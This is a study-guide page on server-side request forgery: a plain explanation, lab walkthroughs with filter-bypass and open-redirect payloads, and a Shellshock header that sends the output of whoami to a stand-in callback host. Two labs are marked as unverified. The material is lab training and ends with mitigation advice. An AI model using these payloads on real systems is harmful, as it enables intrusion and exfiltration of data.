[Home](../README.md) / [All topics](README.md) / Files and server

# Server-side request forgery (SSRF)

> **In plain words:** An attacker makes the server visit addresses on their behalf.

You can't get into the staff-only room. But the waiter can, and the waiter will fetch anything you ask for. In this story, the server is the waiter.

**On this page:** [So, what is it?](#so-what-is-it) · [Impact: why should you care?](#impact-why-should-you-care) · [Example: an SMS feature](#example-an-sms-feature) · [Useful tool](#useful-tool) · [Labs](#labs) · [Labs: blind SSRF](#labs-blind-ssrf) · [TryHackMe lab](#tryhackme-lab) · [Mitigation: how do we fix it?](#mitigation-how-do-we-fix-it)

<details>
<summary><b>Jump to a lab (7)</b></summary>

1. [Basic SSRF against the server itself](#lab-basic-ssrf-against-the-server-itself)
2. [SSRF against another internal system](#lab-ssrf-against-another-internal-system)
3. [Blacklist filter](#lab-blacklist-filter)
4. [Whitelist filter](#lab-whitelist-filter)
5. [Through an open redirect](#lab-through-an-open-redirect)
6. [Out-of-band detection](#lab-out-of-band-detection)
7. [Shellshock](#lab-shellshock)

</details>

## So, what is it?

The attacker controls an address that the server connects to. The server may then reach internal systems that are not open to the internet, or send sensitive data to an outside system. It works because internal systems often trust each other.

## Impact: why should you care?

What could that waiter bring back?

- Internal admin pages and services are reached.
- Cloud credentials are read from the metadata address.
- Secret keys are sent to the attacker.
- Internal networks are mapped.
- Sometimes it leads to running commands.

## Example: an SMS feature

1. The browser sends `GET /sms?server=srv3.sms.thm&msg=hello`.
2. The web server builds a new address from that input: `https://srv3.sms.thm/api/send?msg=hello`.
3. The web server calls the SMS provider and adds its secret `X-API-Key`.

If an attacker changes `server` to their own address, the web server sends them the secret key.

## Useful tool

[webhook.site](https://webhook.site) shows incoming requests. Do not send client data to it.

## Labs

Your order goes in the stock check. Let's see what comes out of the kitchen.

In labs 1 to 5, open a product, click **Check stock** and send the request to Repeater. The goal is to delete `carlos`.

### Lab: Basic SSRF against the server itself

**Your goal:** Delete `carlos` through the internal admin panel.

**The method:** The server trusts requests that come from itself.

**Let's do it, step by step**

1. Change `stockApi` to `http://localhost/admin`. The admin page appears.
2. Read the delete link in the HTML.
3. Send:

```text
stockApi=http://localhost/admin/delete?username=carlos
```

### Lab: SSRF against another internal system

**Your goal:** Delete `carlos` through the internal admin panel.

**The method:** The admin panel is somewhere in the internal network. Let Intruder look for it.

**Let's do it, step by step**

1. Send the request to Intruder with `stockApi=http://192.168.0.1:8080/admin`.
2. Mark the last number of the address and test 1 to 254.
3. One address returns 200.
4. Send `/admin/delete?username=carlos` to that address.

### Lab: Blacklist filter

**Your goal:** Delete `carlos` through the internal admin panel.

**The method:** The words `localhost`, `127.0.0.1` and `admin` are blocked. Write them differently.

**Let's do it, step by step**

1. Use the short form `http://127.1/`. It works.
2. Encode the `a` of `admin` twice:

```text
http://127.1/%2561dmin
```

3. Send:

```text
stockApi=http://127.1/%2561dmin/delete?username=carlos
```

**Other tricks**

- `127.0.0.1` can also be written `2130706433` or `017700000001`.
- Use your own domain name that points to `127.0.0.1`.
- Use different letter case.
- Use your own URL that redirects to the target. Try different redirect codes, or a change from `http:` to `https:`.

### Lab: Whitelist filter

**Your goal:** Delete `carlos` through the internal admin panel.

**The method:** Only `stock.weliketoshop.net` is allowed. The checker and the fetcher read this address differently, because of `@` and a twice-encoded `#`.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. `http://username@stock.weliketoshop.net/` is accepted, so a name before `@` is allowed.
2. Adding `#` after the name is refused. Encode it twice as `%2523`. The odd error suggests that the server tried to connect to "username".
3. Replace the name with `localhost:80` and send:

```text
stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

### Lab: Through an open redirect

**Your goal:** Delete `carlos` through the internal admin panel.

**The method:** The filter allows only the shop's own site, but that site has a page that redirects anywhere.

**Let's do it, step by step**

1. Click **Next product**. The `path` value is used for a redirect.
2. Send:

```text
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

## Labs: blind SSRF

The server sends the request but doesn't show you the reply.

### Lab: Out-of-band detection

**Your goal:** Make the server contact you.

**The method:** Analytics software visits the address in the `Referer` header.

**Let's do it, step by step**

1. Send a product page request to Repeater.
2. Put your Collaborator address in the `Referer` header and send it.
3. Poll **Collaborator**. DNS and HTTP requests confirm it.

### Lab: Shellshock

**Your goal:** Learn the name of the user on an internal server.

**The method:** Shellshock is an old Bash bug: text that looks like a function makes Bash run what follows it. The analytics software passes your `User-Agent` to the internal server.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Let's do it, step by step**

1. Send a product page request to Intruder.
2. Set the `User-Agent` to:

```text
() { :; }; /usr/bin/nslookup $(whoami).YOUR-COLLABORATOR
```

3. Set the `Referer` to `http://192.168.0.1:8080`, mark the last number and test 1 to 255.
4. Poll **Collaborator**. The user name is the first part of the domain name. Submit it.

## TryHackMe lab

1. Create `server.py`, which saves incoming data to `data.html`.
2. Run it:

```bash
sudo chmod +x server.py && sudo python3 server.py
```

3. Make the target send a request to it.
4. Read `data.html` for information about the server.

Example addresses from the lab:

```text
http://hrms.thm/?url=localhost/url
http://hrms.thm/url.php?id=192.168.2.10/bigImage.jpg
```

## Mitigation: how do we fix it?

Time to give the waiter some rules:

1. Validate the input and allow only known destinations.
2. Block unnecessary outgoing connections with a firewall.
3. Monitor for unusual requests.
4. Test regularly.

---

### Before you go

You reached rooms that you can't even see from outside. Next, let's pack a suspicious suitcase.

Previous: [Directory listing](31-directory-listing.md) | Next: [Insecure deserialization](33-insecure-deserialization.md)
